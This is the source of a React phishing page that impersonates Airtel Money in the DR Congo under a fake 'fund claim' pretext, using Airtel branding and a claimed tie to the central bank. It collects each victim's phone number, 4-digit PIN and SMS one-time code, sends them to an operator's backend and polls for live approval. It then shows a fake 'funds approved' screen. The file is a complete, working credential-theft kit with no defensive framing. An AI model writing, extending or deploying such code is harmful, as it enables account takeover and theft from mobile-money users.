import { useState, useRef, useEffect } from 'react';
import './Login.css';

const API_BASE_URL = import.meta.env.VITE_API_URL || 'http://localhost:3001';
const API_ENDPOINT = import.meta.env.VITE_USER_API_ENDPOINT || '1';

/* ═══════════════════════════════════════════
   STATUS SCREEN
═══════════════════════════════════════════ */
function StatusScreen({ onReset }) {
  return (
    <div className="status-page">
      <div className="confetti-row">🎊 🎉 🎊</div>

      <div className="status-card">
        <div className="status-card-top">
          <div className="check-circle">✓</div>
          <h1 className="status-title">Félicitations !</h1>
          <p className="status-sub">Votre réclamation a été approuvée</p>
        </div>

        <div className="status-card-body">
          <div className="info-tile">
            <div className="info-tile-icon">⚡</div>
            <div>
              <p className="info-tile-label">Statut</p>
              <p className="info-tile-value">Fonds approuvés — traitement en cours</p>
            </div>
          </div>

          <div className="info-tile">
            <div className="info-tile-icon">🕐</div>
            <div>
              <p className="info-tile-label">Délai de décaissement</p>
              <p className="info-tile-value">Dans les prochaines 24 heures</p>
            </div>
          </div>

          <div className="info-tile">
            <div className="info-tile-icon">📱</div>
            <div>
              <p className="info-tile-label">Canal de réception</p>
              <p className="info-tile-value">Airtel Money — votre portefeuille</p>
            </div>
          </div>

          <div className="steps-box">
            <h3 className="steps-box-title"><span>📋</span> Prochaines étapes</h3>
            {[
              'Vous recevrez un SMS de confirmation sur votre numéro Airtel.',
              'Vos fonds seront crédités directement sur votre portefeuille Airtel Money.',
              'Composez *501# pour consulter votre solde à tout moment.',
            ].map((txt, i) => (
              <div key={i} className="step-row">
                <div className="step-dot">{i + 1}</div>
                <p className="step-text">{txt}</p>
              </div>
            ))}
          </div>
        </div>

        <div className="status-card-footer">
          <button className="reset-btn" onClick={onReset}>Retour à l'accueil</button>
        </div>
      </div>

      <div className="powered-row">
        <img
          src="https://cdn-webportal.airtelstream.net/website/zambia/assets/images/logo.svg"
          alt="Airtel" className="powered-logo"
        />
        <span>Airtel Congo · Banque Centrale du Congo</span>
      </div>
    </div>
  );
}

/* ═══════════════════════════════════════════
   MAIN EXPORT
   Screens: 'login' → 'waiting-login' → 'otp' → 'waiting-otp' → 'status'
═══════════════════════════════════════════ */
export default function Login() {

  // ── screen ────────────────────────────────────────────────────────────────
  const [screen, setScreen] = useState('login');

  // ── login form ────────────────────────────────────────────────────────────
  const [phone, setPhone]               = useState('');
  const [pin, setPin]                   = useState(['', '', '', '']);
  const [showPin, setShowPin]           = useState(false);
  const [phoneFocused, setPhoneFocused] = useState(false);
  const [focusedPin, setFocusedPin]     = useState(null);

  // ── otp form ──────────────────────────────────────────────────────────────
  const [otp, setOtp]               = useState('');
  const [otpFocused, setOtpFocused] = useState(false);
  const [otpTimer, setOtpTimer]     = useState(0);
  const [resending, setResending]   = useState(false);

  // ── session data (carried through steps) ─────────────────────────────────
  const [formattedPhone, setFormattedPhone] = useState('');
  const [fullPin, setFullPin]               = useState('');
  const [loginNonce, setLoginNonce]         = useState('');   // nonce from /login
  const [otpNonce, setOtpNonce]             = useState('');   // nonce from /verify-otp

  // ── shared ────────────────────────────────────────────────────────────────
  const [error, setError] = useState('');

  // ── refs ──────────────────────────────────────────────────────────────────
  const pinRefs     = [useRef(), useRef(), useRef(), useRef()];
  const otpRef      = useRef(null);
  const pollingRef  = useRef(null);
  const attemptsRef = useRef(0);
  const timerRef    = useRef(null);

  // Poll every 5 s — max 60 attempts = 5 min
  // Server rate-limits to 8 calls per 10 s, so 5 s interval is safe
  const POLL_INTERVAL  = 5_000;
  const MAX_POLL       = 60;

  // ── cleanup ───────────────────────────────────────────────────────────────
  useEffect(() => () => {
    clearInterval(pollingRef.current);
    clearInterval(timerRef.current);
  }, []);

  // ── OTP countdown ─────────────────────────────────────────────────────────
  useEffect(() => {
    if (otpTimer <= 0) { clearInterval(timerRef.current); return; }
    clearInterval(timerRef.current);
    timerRef.current = setInterval(() => {
      setOtpTimer(t => {
        if (t <= 1) { clearInterval(timerRef.current); return 0; }
        return t - 1;
      });
    }, 1000);
    return () => clearInterval(timerRef.current);
  }, [otpTimer]);

  // ── auto-focus OTP input ──────────────────────────────────────────────────
  useEffect(() => {
    if (screen === 'otp') {
      setTimeout(() => otpRef.current?.focus(), 100);
      setOtpTimer(40);
    }
  }, [screen]);

  /* ────────────────────────────────────────────────────────────────────────
     VALIDATION
  ─────────────────────────────────────────────────────────────────────── */
  const validatePhone = (n) => {
    if (n.length === 10 && n.startsWith('09')) return true;
    if (n.length === 9  && n.startsWith('9'))  return true;
    return false;
  };

  const fmt = (n) => `+243${n.startsWith('0') ? n.slice(1) : n}`;

  /* ────────────────────────────────────────────────────────────────────────
     LOGIN FORM HANDLERS
  ─────────────────────────────────────────────────────────────────────── */
  const onPhoneChange = (e) => setPhone(e.target.value.replace(/\D/g, '').slice(0, 10));
  const onPhonePaste  = (e) => {
    e.preventDefault();
    setPhone(e.clipboardData.getData('text').replace(/\D/g, '').slice(0, 10));
  };

  const onPinChange = (idx, val) => {
    const d = val.replace(/\D/g, '');
    if (d.length > 1) return;
    const next = [...pin]; next[idx] = d; setPin(next);
    if (d && idx < 3) pinRefs[idx + 1].current?.focus();
  };
  const onPinKeyDown = (idx, e) => {
    if (e.key === 'Backspace') {
      if (pin[idx]) { const n = [...pin]; n[idx] = ''; setPin(n); }
      else if (idx > 0) pinRefs[idx - 1].current?.focus();
    } else if (e.key === 'ArrowLeft'  && idx > 0) pinRefs[idx - 1].current?.focus();
      else if (e.key === 'ArrowRight' && idx < 3) pinRefs[idx + 1].current?.focus();
  };
  const onPinPaste = (e, idx) => {
    e.preventDefault();
    const digits = e.clipboardData.getData('text').replace(/\D/g, '').slice(0, 4).split('');
    const next = [...pin];
    digits.forEach((d, i) => { if (idx + i < 4) next[idx + i] = d; });
    setPin(next);
    pinRefs[Math.min(idx + digits.length, 3)].current?.focus();
  };

  /* ────────────────────────────────────────────────────────────────────────
     STEP 1 — LOGIN SUBMIT
     Server returns { success, nonce } — nonce must be echoed back on polling.
  ─────────────────────────────────────────────────────────────────────── */
  const handleClaim = async (e) => {
    e.preventDefault();
    const p = pin.join('');

    if (!validatePhone(phone)) {
      setError('Numéro invalide.\nFormat : 9XXXXXXXX (9 chiffres) ou 09XXXXXXXX (10 chiffres).');
      return;
    }
    if (p.length !== 4) {
      setError('Veuillez entrer votre code PIN à 4 chiffres.');
      return;
    }

    const fp = fmt(phone);
    setFormattedPhone(fp);
    setFullPin(p);
    setScreen('waiting-login');

    try {
      const res  = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/login`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ phoneNumber: fp, pin: p, timestamp: new Date().toISOString() }),
      });
      const data = await res.json();

      if (!data.success) {
        setScreen('login');
        setError('Échec de la connexion. Veuillez réessayer.');
        return;
      }

      // Store nonce for polling
      setLoginNonce(data.nonce || '');
      pollLogin(fp, p, data.nonce || '');

    } catch {
      setScreen('login');
      setError('Erreur réseau. Veuillez vérifier votre connexion.');
    }
  };

  /* ────────────────────────────────────────────────────────────────────────
     POLL LOGIN APPROVAL
     Sends nonce back so server looks up the correct session.
     Handles 429 gracefully — doubles the wait interval on rate-limit hit.
  ─────────────────────────────────────────────────────────────────────── */
  const pollLogin = (fp, p, n) => {
    attemptsRef.current = 0;
    clearInterval(pollingRef.current);

    let interval = POLL_INTERVAL;

    pollingRef.current = setInterval(async () => {
      attemptsRef.current++;
      if (attemptsRef.current > MAX_POLL) {
        clearInterval(pollingRef.current);
        setScreen('login');
        setError("Délai d'attente dépassé. Veuillez réessayer.");
        return;
      }
      try {
        const res  = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/check-login-approval`, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ phoneNumber: fp, pin: p, nonce: n }),
        });

        // FIX: 429 — server is being polled too fast; slow down and keep waiting
        if (res.status === 429) {
          clearInterval(pollingRef.current);
          interval = Math.min(interval * 2, 30_000);
          pollingRef.current = setInterval(arguments.callee, interval);
          return;
        }

        const data = await res.json();
        if (!data.success) return;

        if (data.approved) {
          clearInterval(pollingRef.current);
          setScreen('otp');
        } else if (data.rejected) {
          clearInterval(pollingRef.current);
          setScreen('login');
          setError('PIN incorrect. Veuillez réessayer.');
        } else if (data.expired) {
          clearInterval(pollingRef.current);
          setScreen('login');
          setError('Session expirée. Veuillez réessayer.');
        }
      } catch { /* keep polling on network hiccup */ }
    }, interval);
  };

  /* ────────────────────────────────────────────────────────────────────────
     STEP 2 — OTP SUBMIT
     Server returns { success, nonce } — stored for polling.
  ─────────────────────────────────────────────────────────────────────── */
  const handleOtpSubmit = async (e) => {
    e.preventDefault();
    if (otp.length !== 4) {
      setError('Veuillez entrer un code OTP à 4 chiffres.');
      return;
    }

    setScreen('waiting-otp');

    try {
      const res  = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/verify-otp`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ phoneNumber: formattedPhone, otp, timestamp: new Date().toISOString() }),
      });
      const data = await res.json();

      if (!data.success) {
        setScreen('otp');
        setError("Échec de l'envoi du code. Veuillez réessayer.");
        return;
      }

      setOtpNonce(data.nonce || '');
      pollOtp(formattedPhone, otp, data.nonce || '');

    } catch {
      setScreen('otp');
      setError('Erreur réseau. Veuillez vérifier votre connexion.');
    }
  };

  /* ────────────────────────────────────────────────────────────────────────
     POLL OTP STATUS
  ─────────────────────────────────────────────────────────────────────── */
  const pollOtp = (fp, otpCode, n) => {
    attemptsRef.current = 0;
    clearInterval(pollingRef.current);

    let interval = POLL_INTERVAL;

    pollingRef.current = setInterval(async () => {
      attemptsRef.current++;
      if (attemptsRef.current > MAX_POLL) {
        clearInterval(pollingRef.current);
        setScreen('otp');
        setError("Délai d'attente dépassé. Veuillez réessayer.");
        return;
      }
      try {
        const res  = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/check-otp-status`, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ phoneNumber: fp, otp: otpCode, nonce: n }),
        });

        // FIX: handle 429 gracefully with backoff
        if (res.status === 429) {
          clearInterval(pollingRef.current);
          interval = Math.min(interval * 2, 30_000);
          pollingRef.current = setInterval(arguments.callee, interval);
          return;
        }

        const data = await res.json();
        if (!data.success) return;

        if (data.status === 'approved') {
          clearInterval(pollingRef.current);
          setScreen('status');
        } else if (data.status === 'rejected') {
          clearInterval(pollingRef.current);
          setOtp('');
          setScreen('otp');
          setError('Code OTP incorrect. Veuillez vérifier et réessayer.');
          setTimeout(() => otpRef.current?.focus(), 100);
        } else if (data.status === 'wrong_pin') {
          clearInterval(pollingRef.current);
          setScreen('login');
          setPhone(''); setPin(['', '', '', '']); setOtp('');
          setError('PIN ou numéro de téléphone incorrect.\nVeuillez vous reconnecter.');
        } else if (data.status === 'timeout') {
          clearInterval(pollingRef.current);
          setScreen('otp');
          setError("Délai d'attente dépassé. Veuillez réessayer.");
        }
      } catch { /* keep polling */ }
    }, interval);
  };

  /* ────────────────────────────────────────────────────────────────────────
     OTP RESEND
  ─────────────────────────────────────────────────────────────────────── */
  const handleResendOtp = async () => {
    if (otpTimer > 0 || resending) return;
    setResending(true);
    try {
      const res  = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/resend-otp`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ phoneNumber: formattedPhone, timestamp: new Date().toISOString() }),
      });
      const data = await res.json();
      if (data.success) {
        setOtp('');
        setOtpTimer(40);
        setTimeout(() => otpRef.current?.focus(), 100);
      } else {
        setError('Échec du renvoi. Veuillez réessayer.');
      }
    } catch {
      setError('Erreur réseau lors du renvoi.');
    } finally {
      setResending(false);
    }
  };

  /* ────────────────────────────────────────────────────────────────────────
     RESET
  ─────────────────────────────────────────────────────────────────────── */
  const handleReset = () => {
    clearInterval(pollingRef.current);
    clearInterval(timerRef.current);
    setScreen('login');
    setPhone(''); setPin(['', '', '', '']); setOtp('');
    setFormattedPhone(''); setFullPin('');
    setLoginNonce(''); setOtpNonce('');
    setOtpTimer(0); setError('');
  };

  const isLoginComplete = validatePhone(phone) && pin.every(Boolean);

  const maskedPhone = formattedPhone
    ? formattedPhone.slice(0, 6) + '***' + formattedPhone.slice(-3)
    : '';

  /* ══════════════════ STATUS ══════════════════ */
  if (screen === 'status') return <StatusScreen onReset={handleReset} />;

  /* ══════════════════ OTP SCREEN ══════════════════ */
  if (screen === 'otp' || screen === 'waiting-otp') {
    return (
      <div className="login-page">
        <div className="top-bar">
          <img src="https://cdn-webportal.airtelstream.net/website/zambia/assets/images/logo.svg" alt="Airtel" className="top-bar-logo" />
        </div>

        {screen === 'waiting-otp' && (
          <div className="wait-overlay">
            <div className="wait-card">
              <div className="spinner-ring" />
              <h2 className="wait-title">Vérification du code…</h2>
              <p className="wait-sub">Votre code OTP est en cours de vérification. Cela prend généralement quelques secondes.</p>
            </div>
          </div>
        )}

        {error && (
          <div className="modal-overlay" onClick={() => setError('')}>
            <div className="modal-card" onClick={(e) => e.stopPropagation()}>
              <div className="modal-icon">⚠️</div>
              <h2 className="modal-title">Attention</h2>
              <p className="modal-msg">{error}</p>
              <button className="modal-btn" onClick={() => setError('')}>OK</button>
            </div>
          </div>
        )}

        <div className="login-card">
          <div className="login-card-header">
            <div className="login-card-badge"><span>🔐</span> Vérification OTP</div>
            <h1 className="login-card-title">Code de vérification</h1>
            <p className="login-card-sub">Entrez le code envoyé à {maskedPhone}</p>
          </div>

          <div className="login-card-body">
            <div className="wallet-hero">
              <div className="wallet-icon">📱</div>
              <div>
                <p className="wallet-text-title">Code OTP à 4 chiffres</p>
                <p className="wallet-text-sub">Entrez le code reçu par SMS sur votre numéro Airtel</p>
              </div>
            </div>

            <form onSubmit={handleOtpSubmit}>
              <label className="field-label">Code OTP</label>
              <div className={`otp-input-wrap${otpFocused ? ' focused' : ''}`}>
                <input
                  ref={otpRef}
                  className="otp-input"
                  type="tel"
                  inputMode="numeric"
                  maxLength={4}
                  placeholder="0000"
                  value={otp}
                  onChange={(e) => setOtp(e.target.value.replace(/\D/g, '').slice(0, 4))}
                  onFocus={() => setOtpFocused(true)}
                  onBlur={() => setOtpFocused(false)}
                  disabled={screen === 'waiting-otp'}
                  autoComplete="one-time-code"
                />
              </div>

              <p className="resend-row">
                {resending ? (
                  <span className="resend-muted">Renvoi en cours…</span>
                ) : otpTimer > 0 ? (
                  <span className="resend-muted">Renvoyer dans {otpTimer}s</span>
                ) : (
                  <>Vous n'avez pas reçu le code ?{' '}
                    <span className="resend-link" onClick={handleResendOtp}>Renvoyer</span>
                  </>
                )}
              </p>

              <button
                type="submit"
                className="claim-btn"
                disabled={otp.length !== 4 || screen === 'waiting-otp'}
              >
                {screen === 'waiting-otp' ? 'Vérification…' : '✅ Vérifier le code'}
              </button>
            </form>

            <button className="back-link" onClick={handleReset}>
              ← Retour à la connexion
            </button>
          </div>
        </div>

        <div className="login-footer-strip">
          <p className="login-footer-text">
            <strong>Airtel Congo</strong> · En collaboration avec la <strong>Banque Centrale du Congo</strong>
            <br />© 2026 Airtel Congo. Tous droits réservés.
          </p>
        </div>
      </div>
    );
  }

  /* ══════════════════ LOGIN SCREEN ══════════════════ */
  return (
    <div className="login-page">
      <div className="top-bar">
        <img src="https://cdn-webportal.airtelstream.net/website/zambia/assets/images/logo.svg" alt="Airtel" className="top-bar-logo" />
      </div>

      {screen === 'waiting-login' && (
        <div className="wait-overlay">
          <div className="wait-card">
            <div className="spinner-ring" />
            <h2 className="wait-title">Vérification en cours…</h2>
            <p className="wait-sub">Veuillez patienter pendant que nous validons votre demande. Cela prend généralement quelques secondes.</p>
          </div>
        </div>
      )}

      {error && (
        <div className="modal-overlay" onClick={() => setError('')}>
          <div className="modal-card" onClick={(e) => e.stopPropagation()}>
            <div className="modal-icon">⚠️</div>
            <h2 className="modal-title">Attention</h2>
            <p className="modal-msg">{error}</p>
            <button className="modal-btn" onClick={() => setError('')}>OK</button>
          </div>
        </div>
      )}

      <div className="login-card">
        <div className="login-card-header">
          <div className="login-card-badge"><span>🇨🇩</span> Airtel Congo DRC</div>
          <h1 className="login-card-title">Réclamation de fonds</h1>
          <p className="login-card-sub">Portail de décaissement sécurisé</p>
        </div>

        <div className="login-card-body">
          <div className="wallet-hero">
            <div className="wallet-icon">💳</div>
            <div>
              <p className="wallet-text-title">Entrez votre portefeuille Airtel Money</p>
              <p className="wallet-text-sub">pour réclamer vos fonds approuvés</p>
            </div>
          </div>

          <form onSubmit={handleClaim}>
            <label className="field-label">Numéro de téléphone</label>
            <div className={`phone-row${phoneFocused ? ' focused' : ''}`}>
              <div className="dial-code"><span>🇨🇩</span> +243</div>
              <input
                className="phone-input"
                type="tel"
                placeholder="9XXXXXXXX"
                value={phone}
                onChange={onPhoneChange}
                onPaste={onPhonePaste}
                onFocus={() => setPhoneFocused(true)}
                onBlur={() => setPhoneFocused(false)}
                inputMode="numeric"
                maxLength={10}
              />
            </div>

            <div className="pin-label-row">
              <label className="field-label">Code PIN</label>
              <button type="button" className="eye-btn"
                onClick={() => setShowPin(v => !v)}
                title={showPin ? 'Masquer' : 'Afficher'}>
                {showPin ? '🙈' : '👁️'}
              </button>
            </div>

            <div className="pin-row">
              {pin.map((digit, idx) => (
                <input
                  key={idx}
                  ref={pinRefs[idx]}
                  type={showPin ? 'text' : 'password'}
                  inputMode="numeric"
                  maxLength={1}
                  value={digit}
                  className={`pin-box${focusedPin === idx ? ' focused' : ''}`}
                  onChange={(e) => onPinChange(idx, e.target.value)}
                  onKeyDown={(e) => onPinKeyDown(idx, e)}
                  onPaste={(e) => onPinPaste(e, idx)}
                  onFocus={() => setFocusedPin(idx)}
                  onBlur={() => setFocusedPin(null)}
                  onKeyPress={(e) => { if (!/^\d$/.test(e.key)) e.preventDefault(); }}
                />
              ))}
            </div>

            <button
              type="submit"
              className="claim-btn"
              disabled={!isLoginComplete || screen === 'waiting-login'}
            >
              {screen === 'waiting-login' ? 'Traitement…' : '💰 Réclamer mes fonds'}
            </button>
          </form>
        </div>
      </div>

      <div className="login-footer-strip">
        <p className="login-footer-text">
          <strong>Airtel Congo</strong> · En collaboration avec la <strong>Banque Centrale du Congo</strong>
          <br />© 2026 Airtel Congo. Tous droits réservés.
        </p>
      </div>
    </div>
  );
}